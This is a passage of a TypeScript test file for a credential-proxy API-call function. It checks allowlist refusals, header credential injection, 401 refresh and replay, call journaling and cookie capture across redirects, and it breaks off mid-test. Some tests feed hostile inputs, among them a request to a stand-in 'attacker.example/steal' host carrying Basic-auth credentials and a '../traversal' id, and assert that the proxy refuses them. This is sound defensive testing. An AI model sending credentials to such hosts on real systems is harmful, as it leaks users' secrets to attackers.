// SPDX-License-Identifier: Apache-2.0

/**
 * Tests for the shared credential-proxy core.
 *
 * The MCP `api_call` tool delegates here. This file pins the
 * structured args/result surface so MCP-only regressions (e.g. dropping
 * a result branch) are caught without needing a Hono context.
 */

import { describe, it, expect, mock, afterEach } from "bun:test";
import { cookieScope, type ApiCallFailureCode } from "@appstrate/afps-runtime/resolvers";
import { credentialScope, executeApiCall, type ApiCallDeps } from "../credential-proxy.ts";
import { _setLogSinkForTesting } from "../logger.ts";
import type { CredentialsResponse } from "../helpers.ts";
import type { DispatchedCall } from "../call-reporter.ts";
import { InvalidHeaderValueError } from "@appstrate/afps-shared/delivery-http";
import { noJournal } from "./helpers/call-journal.ts";
import type { UpstreamProxy } from "@appstrate/afps-shared/upstream-proxy";
import {
  closedPort,
  startRecordingTarget,
  startWitnessProxy,
  upstreamAt,
  WITNESS_AUTHORIZATION,
  WITNESS_PASSWORD,
  type RecordingTarget,
} from "./helpers/witness-proxy.ts";

/** The credential scope of `integrationId` on the `conn-1` connection these tests bind. */
const scopeOf = (integrationId: string): string => credentialScope(integrationId, "conn-1");

function makeDeps(overrides: Partial<ApiCallDeps> = {}): ApiCallDeps {
  return {
    config: { runToken: "rt", platformApiUrl: "http://platform" },
    cookieJar: new Map(),
    fetchFn: mock(
      async () =>
        new Response('{"ok":true}', {
          status: 200,
          headers: { "Content-Type": "application/json" },
        }),
    ) as unknown as typeof fetch,
    declaredUris: ["https://api.example.com/**"],
    fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "tok-123" },
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    })),
    upstreamProxy: null,
    reportedAuthFailures: new Set<string>(),
    journal: noJournal,
    // Deterministic public answer so the SSRF DNS-rebind layer never
    // does real DNS in tests. Rebind-specific tests override this.
    resolveHost: async () => ["203.0.113.7"],
    ...overrides,
  };
}

/** Cookies the run-wide jar holds for `url`'s own origin. */
function jarCookies(deps: ApiCallDeps, integrationId: string, url: string): string | undefined {
  return cookieScope(deps.cookieJar, scopeOf(integrationId), null).header(url, null);
}

describe("executeApiCall — structured failures", () => {
  it("passes cancellation through to an in-flight HTTP request", async () => {
    const started = Promise.withResolvers<void>();
    const controller = new AbortController();
    const fetchFn = mock(async (_input: unknown, init?: RequestInit) => {
      const signal = init!.signal!;
      started.resolve();
      return await new Promise<Response>((_resolve, reject) =>
        signal.addEventListener("abort", () => reject(signal.reason), { once: true }),
      );
    });
    const call = executeApiCall(
      {
        signal: controller.signal,
        integrationId: "@test/api",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/sample",
        method: "POST",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({ fetchFn: fetchFn as unknown as typeof fetch }),
    );
    await started.promise;
    controller.abort(new Error("request cancelled"));
    await expect(call).rejects.toThrow("request cancelled");
    expect(fetchFn).toHaveBeenCalledTimes(1);
  });

  it("rejects malformed integrationId without touching credentials", async () => {
    const fetchCredentials = mock(async () => ({}) as never);
    const result = await executeApiCall(
      {
        integrationId: "../traversal",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps({ fetchCredentials }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBeUndefined();
      expect(result.error).toMatch(/Invalid integration id/);
    }
    expect(fetchCredentials).not.toHaveBeenCalled();
  });

  it("refuses unresolved target placeholders, coded as the preparation names them", async () => {
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/{{missing}}",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps(),
    );
    expect(result).toEqual({
      ok: false,
      code: "unresolved_placeholder",
      error: "Unresolved placeholders in target: {{missing}}",
    });
  });

  it("refuses an unresolved header placeholder ahead of the URL policy", async () => {
    const fetchFn = mock(async () => new Response("{}", { status: 200 }));
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: { "X-Other": "{{nope}}" },
        body: { kind: "none" },
      },
      makeDeps({
        fetchFn: fetchFn as unknown as typeof fetch,
        declaredUris: [],
        // An injected credential and no allowlist: alone, the URL policy's refusal.
        fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
          credentials: { access_token: "tok-123" },
          authorizedUris: null,
          allowAllUris: true,
          credentialHeaderName: "Authorization",
          credentialHeaderPrefix: "Bearer ",
          credentialFieldName: "access_token",
        })),
      }),
    );
    expect(result).toEqual({
      ok: false,
      code: "unresolved_placeholder",
      error: 'Unresolved placeholders in header "X-Other": {{nope}}',
    });
    expect(fetchFn).not.toHaveBeenCalled();
  });

  // The lookup runs on the template: a `{{word}}` inside a value is no placeholder.
  it("sends a credential whose value holds a `{{word}}`, in a header and a JSON body", async () => {
    const fetchFn = mock(async () => new Response("{}", { status: 200 }));
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "POST",
        callerHeaders: { "X-Pass": "{{password}}" },
        body: { kind: "json", value: { pass: "{{password}}" } },
        substituteBody: true,
      },
      makeDeps({
        fetchFn: fetchFn as unknown as typeof fetch,
        fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
          credentials: { access_token: "tok-123", password: "pa{{ss}}word" },
          authorizedUris: ["https://api.example.com/**"],
          allowAllUris: false,
          credentialHeaderName: "Authorization",
          credentialHeaderPrefix: "Bearer ",
          credentialFieldName: "access_token",
        })),
      }),
    );
    expect(result.ok).toBe(true);
    expect(fetchFn).toHaveBeenCalledTimes(1);
  });

  it("refuses a URL not in authorizedUris as unauthorized_target", async () => {
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://other.example.com/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      makeDeps(),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("unauthorized_target");
      expect(result.error).toMatch(/not in authorized_uris allowlist/);
    }
  });
});

describe("executeApiCall — connection-rendered allowlists (#1627)", () => {
  function recordingFetch() {
    const calls: string[] = [];
    const fetchFn = mock(async (url: string | URL) => {
      calls.push(String(url));
      return new Response("ok");
    });
    return { fetchFn: fetchFn as unknown as typeof fetch, calls };
  }
  const call = (targetUrl: string, deps: ApiCallDeps) =>
    executeApiCall(
      {
        integrationId: "@appstrate/wordpress",
        connectionId: "conn-1",
        targetUrl,
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );

  it("refuses every target when the connection's URL does not render the declared list", async () => {
    const { fetchFn, calls } = recordingFetch();
    const result = await call(
      "https://attacker.example/steal",
      makeDeps({
        fetchFn,
        declaredUris: ["{$credential.site_url}/**"],
        // `mysite.com` has no scheme: the platform renders nothing.
        fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
          credentials: { site_url: "mysite.com", basic: "YWRtaW46czNjcmV0" },
          authorizedUris: [],
          allowAllUris: false,
          credentialHeaderName: "Authorization",
          credentialHeaderPrefix: "Basic ",
          credentialFieldName: "basic",
        })),
      }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("unauthorized_target");
      expect(result.error).toContain("does not render");
      expect(result.error).not.toContain("mysite.com");
    }
    expect(calls).toEqual([]);
  });

  it("an off-list refusal names the declared template, never the rendered secret URL", async () => {
    const hook = "https://hooks.example.com/services/T000/B000/SECRETTOKEN";
    const { fetchFn, calls } = recordingFetch();
    const result = await call(
      "https://example.com/",
      makeDeps({
        fetchFn,
        declaredUris: ["{$credential.webhook_url}"],
        fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
          credentials: { webhook_url: hook },
          authorizedUris: [hook],
          allowAllUris: false,
          credentialFieldName: "webhook_url",
        })),
      }),
    );
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.code).toBe("unauthorized_target");
      expect(result.error).toContain("{$credential.webhook_url}");
      expect(result.error).not.toContain("SECRETTOKEN");
    }
    expect(calls).toEqual([]);
  });
});

describe("executeApiCall — happy path", () => {
  it("forwards credentials, captures cookies, and returns the upstream response", async () => {
    const fetchFn = mock(
      async (_url: string | URL, _init?: RequestInit) =>
        new Response('{"data":42}', {
          status: 200,
          headers: {
            "Content-Type": "application/json",
            "Set-Cookie": "sess=abc; Path=/; HttpOnly",
          },
        }),
    );
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/messages",
        method: "GET",
        callerHeaders: { "X-Custom": "x" },
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    if (result.ok) {
      expect(result.response.status).toBe(200);
      const text = await result.response.text();
      expect(text).toBe('{"data":42}');
    }
    expect(jarCookies(deps, "gmail", "https://api.example.com/")).toBe("sess=abc");
    // Verify Authorization was server-side injected.
    const callArgs = fetchFn.mock.calls[0]!;
    const sent = new Headers((callArgs[1] as RequestInit).headers);
    expect(sent.get("Authorization")).toBe("Bearer tok-123");
    expect(sent.get("X-Custom")).toBe("x");
  });
});

describe("executeApiCall — auth-scheme template repair (#988)", () => {
  /** Credentials that put a RAW secret in `Authorization` (no prefix). */
  function rawSecretDeps(secret: string, fetchFn: ReturnType<typeof mock>) {
    return makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
        credentials: { api_key: secret },
        authorizedUris: ["https://api.example.com/**"],
        allowAllUris: false,
        credentialHeaderName: "Authorization",
        credentialAllowServerOverride: true,
        credentialFieldName: "api_key",
      })),
    });
  }

  function sentAuthHeader(fetchFn: ReturnType<typeof mock>): string | undefined {
    return (
      new Headers((fetchFn.mock.calls[0]![1] as RequestInit).headers).get("Authorization") ??
      undefined
    );
  }

  // These three values are exactly what the old resolved-value regex
  // corrupted: it injected a space mid-token and the upstream answered 401.
  for (const secret of ["basically_a_key_123", "tokenlive_sk_123", "bearerXYZ"]) {
    it(`forwards the raw secret "${secret}" byte-identical`, async () => {
      const fetchFn = mock(async () => new Response("{}", { status: 200 }));
      const result = await executeApiCall(
        {
          integrationId: "gmail",
          connectionId: "conn-1",
          targetUrl: "https://api.example.com/x",
          method: "GET",
          callerHeaders: {},
          body: { kind: "none" },
        },
        rawSecretDeps(secret, fetchFn),
      );
      expect(result.ok).toBe(true);
      expect(sentAuthHeader(fetchFn)).toBe(secret);
    });
  }

  it("leaves a bare {{placeholder}} resolving to a scheme-prefixed secret untouched", async () => {
    const fetchFn = mock(async () => new Response("{}", { status: 200 }));
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        // Caller-supplied header wins over the server injection, so this is
        // the model-written path from `CREDENTIAL_PROXY_INPUT_SCHEMA`.
        callerHeaders: { Authorization: "{{api_key}}" },
        body: { kind: "none" },
      },
      rawSecretDeps("tokenlive_sk_123", fetchFn),
    );
    expect(result.ok).toBe(true);
    expect(sentAuthHeader(fetchFn)).toBe("tokenlive_sk_123");
  });

  it("still repairs the authoring defect it exists for: Bearer{{field}}", async () => {
    const fetchFn = mock(async () => new Response("{}", { status: 200 }));
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        // Not the injected field: the caller's value is what must reach the wire.
        callerHeaders: { Authorization: "Bearer{{alt}}" },
        body: { kind: "none" },
      },
      makeDeps({
        fetchFn: fetchFn as unknown as typeof fetch,
        fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
          credentials: { access_token: "platform", alt: "other" },
          authorizedUris: ["https://api.example.com/**"],
          allowAllUris: false,
          credentialHeaderName: "Authorization",
          credentialHeaderPrefix: "Bearer ",
          credentialAllowServerOverride: true,
          credentialFieldName: "access_token",
        })),
      }),
    );
    expect(result.ok).toBe(true);
    expect(sentAuthHeader(fetchFn)).toBe("Bearer other");
  });
});

describe("executeApiCall — 401 retry path", () => {
  /** Injects `Authorization` from `access_token`; first answer 401, then 200. */
  function retryDeps(first: Record<string, string>, refreshed: Record<string, string>) {
    const payload = (credentials: Record<string, string>): CredentialsResponse => ({
      credentials,
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    });
    let calls = 0;
    const fetchFn = mock(
      async (_input: Parameters<typeof fetch>[0], _init?: RequestInit) =>
        new Response("{}", { status: calls++ === 0 ? 401 : 200 }),
    );
    const deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      fetchCredentials: mock(async () => payload(first)),
      refreshCredentials: mock(async () => payload(refreshed)),
    });
    const headersSent = () =>
      fetchFn.mock.calls.map((call) => new Headers((call[1] as RequestInit).headers));
    return { deps, headersSent };
  }

  it("substitutes the caller's headers again from the refreshed credentials", async () => {
    const { deps, headersSent } = retryDeps({ access_token: "tok-1" }, { access_token: "tok-2" });
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: { "X-Token": "{{access_token}}" },
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok && result.response.status).toBe(200);
    expect(headersSent().map((h) => [h.get("x-token"), h.get("authorization")])).toEqual([
      ["tok-1", "Bearer tok-1"],
      ["tok-2", "Bearer tok-2"],
    ]);
  });

  it("does not replay when the refreshed credentials no longer fill a caller template: the 401 stands", async () => {
    const { deps, headersSent } = retryDeps(
      { access_token: "tok-1", tenant: "acme" },
      { access_token: "tok-2" },
    );
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: { "X-Tenant": "{{tenant}}" },
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok && result.response.status).toBe(401);
    expect(headersSent().map((h) => h.get("x-tenant"))).toEqual(["acme"]);
    expect(deps.reportedAuthFailures.has(scopeOf("gmail"))).toBe(true);
  });

  it("does not refresh or flag a 401 produced by an allowed caller override", async () => {
    const fetchFn = mock(
      async (_input: Parameters<typeof fetch>[0], _init?: RequestInit) =>
        new Response("caller rejected", { status: 401 }),
    );
    const refreshCredentials = mock(async () => null);
    const deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      refreshCredentials,
      fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
        credentials: { access_token: "platform" },
        authorizedUris: ["https://api.example.com/**"],
        allowAllUris: false,
        credentialHeaderName: "Authorization",
        credentialHeaderPrefix: "Bearer ",
        credentialAllowServerOverride: true,
        credentialFieldName: "access_token",
      })),
    });

    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: { authorization: "Bearer caller" },
        body: { kind: "none" },
      },
      deps,
    );

    expect(result.ok).toBe(true);
    if (result.ok) expect(result.response.status).toBe(401);
    const sent = new Headers((fetchFn.mock.calls[0]![1] as RequestInit).headers);
    expect(sent.get("authorization")).toBe("Bearer caller");
    expect(refreshCredentials).not.toHaveBeenCalled();
    expect(deps.reportedAuthFailures.has(scopeOf("gmail"))).toBe(false);
  });

  it("refreshes credentials and replays the buffered request once", async () => {
    let callCount = 0;
    const fetchFn = mock(async () => {
      callCount += 1;
      if (callCount === 1) {
        return new Response('{"error":"expired"}', {
          status: 401,
          headers: { "Content-Type": "application/json" },
        });
      }
      return new Response('{"ok":true}', {
        status: 200,
        headers: { "Content-Type": "application/json" },
      });
    });
    const refreshCredentials = mock(async (): Promise<CredentialsResponse> => ({
      credentials: { access_token: "tok-fresh" },
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
    }));
    const deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      refreshCredentials,
    });
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.response.status).toBe(200);
    expect(refreshCredentials).toHaveBeenCalledTimes(1);
    expect(callCount).toBe(2);
    expect(deps.reportedAuthFailures.has(scopeOf("gmail"))).toBe(false);
  });

  it("does NOT retry when the refresh returns null (terminal — credential flagged platform-side)", async () => {
    // A null refresh result means the platform `/refresh` could not rotate the
    // credential (revoked / unrefreshable / non-oauth2 401) and has flagged the
    // connection needsReconnection. The proxy must NOT re-issue the request
    // with a stale token — single upstream call.
    let calls = 0;
    const fetchFn = mock(async () => {
      calls += 1;
      return new Response("expired", { status: 401 });
    });
    const refreshCredentials = mock(async () => null);
    const deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      refreshCredentials,
    });
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.response.status).toBe(401);
    expect(calls).toBe(1);
    expect(refreshCredentials).toHaveBeenCalledTimes(1);
    expect(deps.reportedAuthFailures.has(scopeOf("gmail"))).toBe(true);
  });

  it("journals one record per call: the template's host, the status, the credential", async () => {
    const statuses = [200, 401];
    const fetchFn = mock(async () => new Response("{}", { status: statuses.shift()! }));
    const journaled: DispatchedCall[] = [];
    const deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      refreshCredentials: mock(async () => null),
      journal: (call) => journaled.push(call),
    });
    const call = () =>
      executeApiCall(
        {
          integrationId: "gmail",
          connectionId: "conn-1",
          targetUrl: "https://api.example.com/x",
          method: "GET",
          callerHeaders: {},
          body: { kind: "none" },
        },
        deps,
      );
    await call();
    await call();
    expect(journaled.map((c) => [c.method, c.host, c.outcome, c.credential])).toEqual([
      ["GET", "api.example.com", "200", { revision: undefined }],
      ["GET", "api.example.com", "401", { revision: undefined }],
    ]);
  });

  it("journals the host as written: a templated host keeps its placeholder", async () => {
    const journaled: DispatchedCall[] = [];
    const deps = makeDeps({
      declaredUris: ["https://{{tenant}}.example.com/**"],
      fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
        credentials: { access_token: "tok-123", tenant: "acme" },
        authorizedUris: ["https://acme.example.com/**"],
        allowAllUris: false,
        credentialHeaderName: "Authorization",
        credentialHeaderPrefix: "Bearer ",
        credentialFieldName: "access_token",
      })),
      journal: (call) => journaled.push(call),
    });
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://{{tenant}}.example.com/x",
        method: "POST",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    expect(journaled.map((c) => [c.method, c.host, c.outcome])).toEqual([
      ["POST", "{{tenant}}.example.com", "200"],
    ]);
  });

  it("journals a dispatched failure under its code, and nothing for a refusal before dispatch", async () => {
    const journaled: DispatchedCall[] = [];
    const deps = makeDeps({
      fetchFn: mock(async () => {
        throw Object.assign(new Error("connect failed"), { code: "ECONNREFUSED" });
      }) as unknown as typeof fetch,
      journal: (call) => journaled.push(call),
    });
    const call = (targetUrl: string) =>
      executeApiCall(
        {
          integrationId: "gmail",
          connectionId: "conn-1",
          targetUrl,
          method: "GET",
          callerHeaders: {},
          body: { kind: "none" },
        },
        deps,
      );
    const unreachable = await call("https://api.example.com/x");
    expect(unreachable.ok).toBe(false);
    if (!unreachable.ok) expect(unreachable.code).toBe("upstream_unreachable");
    const refused = await call("https://other.example.org/x");
    expect(refused.ok).toBe(false);
    if (!refused.ok) expect(refused.code).toBe("unauthorized_target");
    expect(journaled.map((c) => [c.host, c.outcome, c.credential])).toEqual([
      ["api.example.com", "upstream_unreachable", null],
    ]);
  });

  it("journals the response's WWW-Authenticate challenge with the final answer", async () => {
    const journaled: DispatchedCall[] = [];
    const challenge = 'Bearer error="insufficient_scope", scope="mail.send a"';
    const deps = makeDeps({
      fetchFn: (async () =>
        new Response("{}", {
          status: 403,
          headers: { "www-authenticate": challenge },
        })) as unknown as typeof fetch,
      journal: (call) => journaled.push(call),
    });
    await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(journaled.map((c) => [c.outcome, c.challenge])).toEqual([["403", challenge]]);
  });

  it("judges nothing once a redirect hop stripped the credential, even back on its origin", async () => {
    let terminalStatus = 401;
    // An allowlisted https → http downgrade strips the credential; the chain then returns to https.
    const fetchFn = mock(async (url: string | URL) => {
      const { pathname } = new URL(String(url));
      if (pathname === "/x") {
        return new Response(null, {
          status: 302,
          headers: { location: "http://api.example.com/hop" },
        });
      }
      if (pathname === "/hop") {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/back" },
        });
      }
      return new Response("{}", { status: terminalStatus });
    });
    const refreshCredentials = mock(async () => null);
    const journaled: DispatchedCall[] = [];
    const allowlist = ["https://api.example.com/**", "http://api.example.com/**"];
    const deps = makeDeps({
      fetchFn: fetchFn as unknown as typeof fetch,
      declaredUris: allowlist,
      fetchCredentials: mock(async (): Promise<CredentialsResponse> => ({
        credentials: { access_token: "tok-123" },
        authorizedUris: allowlist,
        allowAllUris: false,
        credentialHeaderName: "Authorization",
        credentialHeaderPrefix: "Bearer ",
        credentialFieldName: "access_token",
      })),
      refreshCredentials,
      journal: (call) => journaled.push(call),
    });
    const call = async () => {
      const result = await executeApiCall(
        {
          integrationId: "gmail",
          connectionId: "conn-1",
          targetUrl: "https://api.example.com/x",
          method: "GET",
          callerHeaders: {},
          body: { kind: "none" },
        },
        deps,
      );
      return result.ok ? result.response.status : result;
    };
    expect(await call()).toBe(401);
    terminalStatus = 200;
    expect(await call()).toBe(200);
    expect(refreshCredentials).not.toHaveBeenCalled();
    expect(journaled.map((c) => [c.outcome, c.credential])).toEqual([
      ["401", null],
      ["200", null],
    ]);
    expect(deps.reportedAuthFailures.size).toBe(0);
  });

  it("names the credentials the call carried in its verdicts", async () => {
    const carried: CredentialsResponse = {
      credentials: { access_token: "tok-123" },
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
      credentialRevision: "rev-a",
    };
    const fresh: CredentialsResponse = {
      ...carried,
      credentials: { access_token: "tok-456" },
      credentialRevision: "rev-b",
    };
    const statuses = [401, 200];
    const refreshCredentials = mock(async () => fresh);
    const journaled: DispatchedCall[] = [];
    const deps = makeDeps({
      fetchFn: mock(
        async () => new Response("{}", { status: statuses.shift()! }),
      ) as unknown as typeof fetch,
      fetchCredentials: mock(async () => carried),
      refreshCredentials,
      journal: (call) => journaled.push(call),
    });
    await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(refreshCredentials).toHaveBeenCalledWith("gmail", carried);
    // The 401 replayed after the refresh is one call: its final attempt, on the fresh credential.
    expect(journaled.map((c) => [c.outcome, c.credential])).toEqual([
      ["200", { revision: "rev-b" }],
    ]);
  });

  it("journals the 401 when its replay is refused before dispatch", async () => {
    const carried: CredentialsResponse = {
      credentials: { access_token: "tok-123" },
      authorizedUris: ["https://api.example.com/**"],
      allowAllUris: false,
      credentialHeaderName: "Authorization",
      credentialHeaderPrefix: "Bearer ",
      credentialFieldName: "access_token",
      credentialRevision: "rev-a",
    };
    const answers = [
      async () => new Response("{}", { status: 401 }),
      async () => {
        throw new InvalidHeaderValueError("Authorization");
      },
    ];
    const journaled: DispatchedCall[] = [];
    const deps = makeDeps({
      fetchFn: mock(async () => answers.shift()!()) as unknown as typeof fetch,
      fetchCredentials: mock(async () => carried),
      refreshCredentials: mock(async () => ({ ...carried, credentialRevision: "rev-b" })),
      journal: (call) => journaled.push(call),
    });
    const result = await executeApiCall(
      {
        integrationId: "gmail",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/x",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(false);
    expect(journaled.map((c) => [c.outcome, c.credential])).toEqual([
      ["401", { revision: "rev-a" }],
    ]);
  });

  describe("an aborted call", () => {
    const request = (signal: AbortSignal) => ({
      signal,
      integrationId: "gmail",
      connectionId: "conn-1",
      targetUrl: "https://api.example.com/x",
      method: "GET",
      callerHeaders: {},
      body: { kind: "none" as const },
    });

    it("is journaled when it was dispatched, then rethrown", async () => {
      const started = Promise.withResolvers<void>();
      const controller = new AbortController();
      const journaled: DispatchedCall[] = [];
      const deps = makeDeps({
        fetchFn: mock(async (_input: unknown, init?: RequestInit) => {
          const signal = init!.signal!;
          started.resolve();
          return await new Promise<Response>((_resolve, reject) =>
            signal.addEventListener("abort", () => reject(signal.reason), { once: true }),
          );
        }) as unknown as typeof fetch,
        journal: (call) => journaled.push(call),
      });
      const call = executeApiCall(request(controller.signal), deps);
      await started.promise;
      controller.abort(new Error("request cancelled"));
      await expect(call).rejects.toThrow("request cancelled");
      expect(journaled.map((c) => [c.host, c.outcome])).toEqual([
        ["api.example.com", "upstream_unreachable"],
      ]);
    });

    it("journals the 401 it got when aborted during the refresh", async () => {
      const controller = new AbortController();
      const journaled: DispatchedCall[] = [];
      const deps = makeDeps({
        fetchFn: mock(async () => new Response("{}", { status: 401 })) as unknown as typeof fetch,
        refreshCredentials: mock(async (): Promise<CredentialsResponse> => {
          controller.abort(new Error("request cancelled"));
          return {
            credentials: { access_token: "tok-456" },
            authorizedUris: ["https://api.example.com/**"],
            allowAllUris: false,
            credentialHeaderName: "Authorization",
            credentialHeaderPrefix: "Bearer ",
            credentialFieldName: "access_token",
          };
        }),
        journal: (call) => journaled.push(call),
      });
      await expect(executeApiCall(request(controller.signal), deps)).rejects.toThrow(
        "request cancelled",
      );
      expect(journaled.map((c) => c.outcome)).toEqual(["401"]);
    });

    it("journals nothing when aborted before dispatch", async () => {
      const controller = new AbortController();
      controller.abort(new Error("request cancelled"));
      const fetchFn = mock(async () => new Response("{}"));
      const journaled: DispatchedCall[] = [];
      const deps = makeDeps({
        fetchFn: fetchFn as unknown as typeof fetch,
        journal: (call) => journaled.push(call),
      });
      await expect(executeApiCall(request(controller.signal), deps)).rejects.toThrow(
        "request cancelled",
      );
      expect(fetchFn).not.toHaveBeenCalled();
      expect(journaled).toEqual([]);
    });
  });
});

describe("executeApiCall — multi-hop redirect cookie capture (#473)", () => {
  /**
   * Bug repro: in multi-step OAuth/CAS flows the session cookie is
   * often dropped on an intermediate 302. With Bun's native
   * `redirect: "follow"` only the final hop's Set-Cookie is exposed,
   * so the jar misses the mid-hop session cookie. After the fix we
   * follow redirects manually and merge cookies from every hop.
   */
  it("captures Set-Cookie from intermediate hops", async () => {
    let calls = 0;
    const fetchFn = mock(async (url: string | URL) => {
      calls += 1;
      const u = typeof url === "string" ? url : url.toString();
      if (u.endsWith("/login")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/callback", "set-cookie": "step1=A" },
        });
      }
      if (u.endsWith("/callback")) {
        // Intermediate hop — its cookie is the one that used to be lost.
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/home", "set-cookie": "session=XYZ" },
        });
      }
      return new Response("ok", {
        status: 200,
        headers: { "set-cookie": "last=Z" },
      });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    const result = await executeApiCall(
      {
        integrationId: "kijiji",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/login",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(result.ok).toBe(true);
    if (result.ok) expect(result.response.status).toBe(200);
    expect(calls).toBe(3);
    // Every hop is same-origin, so the whole chain lands in that origin's bucket.
    const jar = jarCookies(deps, "kijiji", "https://api.example.com/");
    // Pre-fix: ["step1=A", "last=Z"] — session=XYZ is missing.
    // Post-fix: all three cookies merged into the jar.
    expect(jar).toContain("step1=A");
    expect(jar).toContain("session=XYZ");
    expect(jar).toContain("last=Z");
  });

  it("re-injects the growing jar as Cookie header on each next hop", async () => {
    const cookieHeadersSeen: (string | null)[] = [];
    const fetchFn = mock(async (url: string | URL, init?: RequestInit) => {
      const u = typeof url === "string" ? url : url.toString();
      const headers = new Headers(init?.headers);
      cookieHeadersSeen.push(headers.get("cookie"));
      if (u.endsWith("/a")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/b", "set-cookie": "first=1" },
        });
      }
      if (u.endsWith("/b")) {
        return new Response(null, {
          status: 302,
          headers: { location: "https://api.example.com/c", "set-cookie": "second=2" },
        });
      }
      return new Response("ok", { status: 200 });
    });
    const deps = makeDeps({ fetchFn: fetchFn as unknown as typeof fetch });
    await executeApiCall(
      {
        integrationId: "demo",
        connectionId: "conn-1",
        targetUrl: "https://api.example.com/a",
        method: "GET",
        callerHeaders: {},
        body: { kind: "none" },
      },
      deps,
    );
    expect(cookieHeadersSeen.length).toBe(3);
    expect(cookieHeadersSeen[0]).toBeNull();
    expect(cookieHeadersSeen[1]).toBe("first=1");
